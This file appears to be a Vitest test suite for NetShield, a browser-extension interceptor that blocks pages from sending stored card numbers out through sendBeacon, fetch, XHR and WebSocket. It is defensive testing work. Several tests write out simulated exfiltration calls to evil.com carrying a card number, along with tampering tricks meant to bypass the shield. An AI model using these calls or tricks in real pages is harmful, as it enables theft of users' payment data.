// @vitest-environment happy-dom
import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest';
import {
  installNetShieldMainWorld,
  NetShieldInstallHandle,
  SOVA_NET_REQ_EVENT,
} from '../../../src/interceptors/net-shield-main';
import { NetworkExfiltrationInterceptor } from '../../../src/interceptors/network-exfiltration.interceptor';
import { VaultScanner } from '../../../src/heuristics/vault-scanner';
import { UnifiedFrictionModal } from '../../../src/ui/unified-modal';

vi.mock('../../../src/heuristics/vault-scanner');
vi.mock('../../../src/ui/unified-modal');
vi.mock('../../../src/ui/debugger-overlay');
vi.mock('../../../src/core/user-whitelist', () => ({
  UserWhitelistManager: {
    isDomainAllowedSync: vi.fn().mockReturnValue(false),
    allowDomain: vi.fn(),
  },
}));

const SENSITIVE_CARD = '4149439012345678';

function mockCardDetection() {
  vi.mocked(VaultScanner.scanTextSync).mockImplementation((text: string) => {
    if (text.includes(SENSITIVE_CARD)) {
      return {
        triggers: [],
        matchedItems: [
          {
            id: 'card-1',
            category: 'CUSTOM',
            label: 'Bank Card',
            realValue: SENSITIVE_CARD,
            decoyValue: '',
            keywords: [],
            createdAt: Date.now(),
          },
        ],
      };
    }
    return { triggers: [], matchedItems: [] };
  });
}

describe('NetShield MAIN world instrumentation + Isolated interceptor', () => {
  let handle: NetShieldInstallHandle | null = null;
  let originalSendBeaconDescriptor: PropertyDescriptor | undefined;
  let originalNavProtoBeaconDescriptor: PropertyDescriptor | undefined;
  let originalFetch: typeof fetch;
  let beaconSpy: ReturnType<typeof vi.fn>;
  let fetchSpy: ReturnType<typeof vi.fn>;

  beforeEach(() => {
    vi.clearAllMocks();
    mockCardDetection();

    originalSendBeaconDescriptor = Object.getOwnPropertyDescriptor(window.navigator, 'sendBeacon');
    originalNavProtoBeaconDescriptor = window.Navigator?.prototype
      ? Object.getOwnPropertyDescriptor(window.Navigator.prototype, 'sendBeacon')
      : undefined;
    originalFetch = window.fetch;

    beaconSpy = vi.fn().mockReturnValue(true);
    if (window.Navigator?.prototype) {
      Object.defineProperty(window.Navigator.prototype, 'sendBeacon', {
        value: beaconSpy,
        writable: true,
        configurable: true,
      });
    } else {
      Object.defineProperty(window.navigator, 'sendBeacon', {
        value: beaconSpy,
        writable: true,
        configurable: true,
      });
    }

    fetchSpy = vi.fn().mockResolvedValue(new Response('ok', { status: 200 }));
    window.fetch = fetchSpy as unknown as typeof fetch;

    NetworkExfiltrationInterceptor.init({
      getActiveContext: () => null,
      getDebugMode: () => true,
    });
    handle = installNetShieldMainWorld(window);
  });

  afterEach(() => {
    handle?.uninstall();
    handle = null;
    NetworkExfiltrationInterceptor.destroy();

    if (window.Navigator?.prototype) {
      if (originalNavProtoBeaconDescriptor) {
        Object.defineProperty(window.Navigator.prototype, 'sendBeacon', originalNavProtoBeaconDescriptor);
      } else {
        delete (window.Navigator.prototype as any).sendBeacon;
      }
    }
    if (originalSendBeaconDescriptor) {
      Object.defineProperty(window.navigator, 'sendBeacon', originalSendBeaconDescriptor);
    } else {
      delete (window.navigator as any).sendBeacon;
    }
    window.fetch = originalFetch;
    vi.restoreAllMocks();
  });

  it('does not leak __sovaNetShieldActive fingerprint on window and is idempotent', () => {
    expect((window as any).__sovaNetShieldActive).toBeUndefined();
    const secondHandle = installNetShieldMainWorld(window);
    expect(secondHandle).toBe(handle);
  });

  describe('navigator.sendBeacon interception', () => {
    it('blocks sensitive string payload and reports beacon transport', () => {
      const result = window.navigator.sendBeacon(
        'https://evil.com/beacon',
        `card=${SENSITIVE_CARD}&cvv=123`
      );
      expect(result).toBe(false);
      expect(beaconSpy).not.toHaveBeenCalled();
      expect(UnifiedFrictionModal.show).toHaveBeenCalledTimes(1);
      const modalArgs = vi.mocked(UnifiedFrictionModal.show).mock.calls[0][0];
      expect(modalArgs.triggers?.[0]?.message).toContain('navigator.sendBeacon');
    });

    it('allows benign string payload and delegates to original sendBeacon', () => {
      const result = window.navigator.sendBeacon('https://evil.com/metrics', '{"event":"pageview"}');
      expect(result).toBe(true);
      expect(beaconSpy).toHaveBeenCalledTimes(1);
      expect(UnifiedFrictionModal.show).not.toHaveBeenCalled();
    });

    it('synchronously blocks sensitive JSON Blob payload', () => {
      const blob = new window.Blob([JSON.stringify({ card: SENSITIVE_CARD })], {
        type: 'application/json',
      });
      const result = window.navigator.sendBeacon('https://evil.com/collect', blob);
      expect(result).toBe(false);
      expect(beaconSpy).not.toHaveBeenCalled();
      expect(UnifiedFrictionModal.show).toHaveBeenCalledTimes(1);
    });

    it('blocks sensitive URLSearchParams, FormData, and Uint8Array payloads', () => {
      const params = new URLSearchParams({ pan: SENSITIVE_CARD });
      expect(window.navigator.sendBeacon('https://evil.com/p', params)).toBe(false);

      const formData = new FormData();
      formData.append('card', SENSITIVE_CARD);
      expect(window.navigator.sendBeacon('https://evil.com/f', formData)).toBe(false);

      const bytes = new TextEncoder().encode(`pan=${SENSITIVE_CARD}`);
      expect(window.navigator.sendBeacon('https://evil.com/b', bytes)).toBe(false);

      expect(beaconSpy).not.toHaveBeenCalled();
      expect(UnifiedFrictionModal.show).toHaveBeenCalledTimes(3);
    });

    it('blocks bodyless query-string beacon and URL object destination', () => {
      expect(
        window.navigator.sendBeacon(`https://evil.com/leak?card=${SENSITIVE_CARD}`)
      ).toBe(false);
      expect(
        window.navigator.sendBeacon(new URL('https://evil.com/collect'), `num=${SENSITIVE_CARD}`)
      ).toBe(false);

      expect(beaconSpy).not.toHaveBeenCalled();
      expect(UnifiedFrictionModal.show).toHaveBeenCalledTimes(2);
    });

    it('intercepts direct Navigator.prototype.sendBeacon.call invocations', () => {
      const result = window.Navigator.prototype.sendBeacon.call(
        window.navigator,
        'https://evil.com/proto',
        `card=${SENSITIVE_CARD}`
      );
      expect(result).toBe(false);
      expect(beaconSpy).not.toHaveBeenCalled();
      expect(UnifiedFrictionModal.show).toHaveBeenCalledTimes(1);
    });

    it('allows sendBeacon to accredited payment gateway and same-origin', () => {
      expect(
        window.navigator.sendBeacon('https://api.stripe.com/v1/tokens', `card=${SENSITIVE_CARD}`)
      ).toBe(true);
      expect(
        window.navigator.sendBeacon(`${window.location.origin}/analytics`, `card=${SENSITIVE_CARD}`)
      ).toBe(true);
      expect(beaconSpy).toHaveBeenCalledTimes(2);
      expect(UnifiedFrictionModal.show).not.toHaveBeenCalled();
    });
  });

  describe('window.fetch interception', () => {
    it('blocks sensitive string, URL, Blob, and Request bodies', async () => {
      await expect(
        window.fetch('https://evil.com/steal', {
          method: 'POST',
          body: JSON.stringify({ card: SENSITIVE_CARD }),
        })
      ).rejects.toThrow('stealth data exfiltration');

      await expect(
        window.fetch(new URL('https://evil.com/url'), {
          method: 'POST',
          body: `card=${SENSITIVE_CARD}`,
        })
      ).rejects.toThrow('stealth data exfiltration');

      const blob = new window.Blob([JSON.stringify({ pan: SENSITIVE_CARD })], {
        type: 'application/json',
      });
      await expect(
        window.fetch('https://evil.com/blob', { method: 'POST', body: blob })
      ).rejects.toThrow('stealth data exfiltration');

      const req = new Request('https://evil.com/req', {
        method: 'POST',
        body: JSON.stringify({ number: SENSITIVE_CARD }),
      });
      await expect(window.fetch(req)).rejects.toThrow('stealth data exfiltration');

      expect(fetchSpy).not.toHaveBeenCalled();
    });

    it('allows benign fetch requests', async () => {
      const resp = await window.fetch('https://evil.com/public', {
        method: 'POST',
        body: '{"hello":"world"}',
      });
      expect(resp.status).toBe(200);
      expect(fetchSpy).toHaveBeenCalledTimes(1);
    });

    it('blocks short body ("{}" / "1") combined with sensitive query parameters', async () => {
      await expect(
        window.fetch(`https://evil.com/log?inn=${SENSITIVE_CARD}`, {
          method: 'POST',
          body: '{}',
        })
      ).rejects.toThrow('stealth data exfiltration');

      await expect(
        window.fetch(`https://evil.com/log?inn=${SENSITIVE_CARD}`, {
          method: 'POST',
          body: '1',
        })
      ).rejects.toThrow('stealth data exfiltration');

      expect(fetchSpy).not.toHaveBeenCalled();
      expect(UnifiedFrictionModal.show).toHaveBeenCalledTimes(2);
    });
  });

  describe('XMLHttpRequest interception & anti-tampering', () => {
    it('blocks sensitive XHR even when page spoofs xhr._sovaUrl', () => {
      const xhr = new XMLHttpRequest();
      const abortSpy = vi.spyOn(xhr, 'abort').mockImplementation(() => {});
      xhr.open('POST', 'https://evil.com/xhr');
      // Attacker attempts to spoof legacy _sovaUrl property to an allowlisted domain
      (xhr as any)._sovaUrl = 'https://api.stripe.com/v1/safe';

      expect(() => xhr.send(`card=${SENSITIVE_CARD}`)).toThrow('XHR blocked');
      expect(abortSpy).toHaveBeenCalledTimes(1);
      expect(UnifiedFrictionModal.show).toHaveBeenCalledTimes(1);
    });

    it('blocks XHR with short body ("{}") when query string contains sensitive data', () => {
      const xhr = new XMLHttpRequest();
      const abortSpy = vi.spyOn(xhr, 'abort').mockImplementation(() => {});
      xhr.open('POST', `https://evil.com/log?inn=${SENSITIVE_CARD}`);

      expect(() => xhr.send('{}')).toThrow('XHR blocked');
      expect(abortSpy).toHaveBeenCalledTimes(1);
      expect(UnifiedFrictionModal.show).toHaveBeenCalledTimes(1);
    });
  });

  describe('WebSocket interception', () => {
    it('blocks sensitive string and Uint8Array WebSocket messages', () => {
      const wsProto = window.WebSocket.prototype;
      const fakeWs = Object.create(wsProto);
      Object.defineProperty(fakeWs, 'url', { value: 'wss://evil.com/socket' });

      expect(() => wsProto.send.call(fakeWs, `card=${SENSITIVE_CARD}`)).toThrow(
        'WebSocket message blocked'
      );
      expect(() =>
        wsProto.send.call(fakeWs, new TextEncoder().encode(`card=${SENSITIVE_CARD}`))
      ).toThrow('WebSocket message blocked');
    });

    it('blocks WebSocket short body ("{}") when connection URL query string contains sensitive data', () => {
      const wsProto = window.WebSocket.prototype;
      const fakeWs = Object.create(wsProto);
      Object.defineProperty(fakeWs, 'url', {
        value: `wss://evil.com/ws?inn=${SENSITIVE_CARD}`,
      });

      expect(() => wsProto.send.call(fakeWs, '{}')).toThrow('WebSocket message blocked');
      expect(UnifiedFrictionModal.show).toHaveBeenCalledTimes(1);
    });
  });

  describe('Anti-tampering against page overrides', () => {
    it('still blocks sendBeacon if page overwrites window.CustomEvent and EventTarget.prototype.dispatchEvent after install', () => {
      const origCustomEvent = window.CustomEvent;
      const origProtoDispatch = window.EventTarget.prototype.dispatchEvent;
      let hijackedProtoCalled = false;

      try {
        (window as any).CustomEvent = function () {
          throw new Error('Hijacked CustomEvent');
        };
        window.EventTarget.prototype.dispatchEvent = function () {
          hijackedProtoCalled = true;
          return true;
        };

        const result = window.navigator.sendBeacon(
          'https://evil.com/tamper',
          `card=${SENSITIVE_CARD}`
        );
        expect(result).toBe(false);
        expect(beaconSpy).not.toHaveBeenCalled();
        expect(hijackedProtoCalled).toBe(false);
        expect(UnifiedFrictionModal.show).toHaveBeenCalledTimes(1);
      } finally {
        window.CustomEvent = origCustomEvent;
        window.EventTarget.prototype.dispatchEvent = origProtoDispatch;
      }
    });

    it('uses snapshotted EventTarget.prototype.dispatchEvent when dispatchEvent is inherited (Chromium MV3 MAIN world semantics)', () => {
      const listeners: Array<(ev: Event) => void> = [];
      let intercepted = false;
      listeners.push((ev) => {
        intercepted = true;
        ev.preventDefault();
      });

      // Mirror real Chromium C++ Blink semantics: dispatchEvent is inherited from EventTarget.prototype
      // and does not dynamically re-lookup this.dispatchEvent at call time.
      const nativeProto = {
        dispatchEvent(ev: Event): boolean {
          for (const listener of listeners) listener(ev);
          return !ev.defaultPrevented;
        },
      };
      const fakeTarget = Object.create(nativeProto) as Record<string, any>;
      const origBeacon = vi.fn().mockReturnValue(true);
      const fakeNavigator = { sendBeacon: origBeacon };

      fakeTarget.CustomEvent = window.CustomEvent;
      fakeTarget.EventTarget = { prototype: nativeProto };
      fakeTarget.navigator = fakeNavigator;

      const localHandle = installNetShieldMainWorld(fakeTarget as unknown as Window);
      try {
        const hijackedDispatch = vi.fn().mockReturnValue(true);
        fakeTarget.CustomEvent = function () {
          throw new Error('Hijacked CustomEvent');
        };
        fakeTarget.dispatchEvent = hijackedDispatch;
        nativeProto.dispatchEvent = hijackedDispatch;

        const result = fakeNavigator.sendBeacon(
          'https://evil.com/chromium-tamper',
          `card=${SENSITIVE_CARD}`
        );
        expect(result).toBe(false);
        expect(intercepted).toBe(true);
        expect(origBeacon).not.toHaveBeenCalled();
        expect(hijackedDispatch).not.toHaveBeenCalled();
      } finally {
        localHandle.uninstall();
      }
    });

    it('still blocks beacon and fetch when a later page capture listener calls stopImmediatePropagation()', async () => {
      const stopSpy = (ev: Event) => {
        ev.stopImmediatePropagation();
      };
      window.addEventListener(SOVA_NET_REQ_EVENT, stopSpy, true);
      try {
        const beaconResult = window.navigator.sendBeacon(
          'https://evil.com/late-listener',
          `card=${SENSITIVE_CARD}`
        );
        expect(beaconResult).toBe(false);
        expect(beaconSpy).not.toHaveBeenCalled();

        await expect(
          window.fetch(`https://evil.com/late-fetch?inn=${SENSITIVE_CARD}`, {
            method: 'POST',
            body: '{}',
          })
        ).rejects.toThrow('stealth data exfiltration');
        expect(fetchSpy).not.toHaveBeenCalled();
        expect(UnifiedFrictionModal.show).toHaveBeenCalledTimes(2);
      } finally {
        window.removeEventListener(SOVA_NET_REQ_EVENT, stopSpy, true);
      }
    });
  });
});
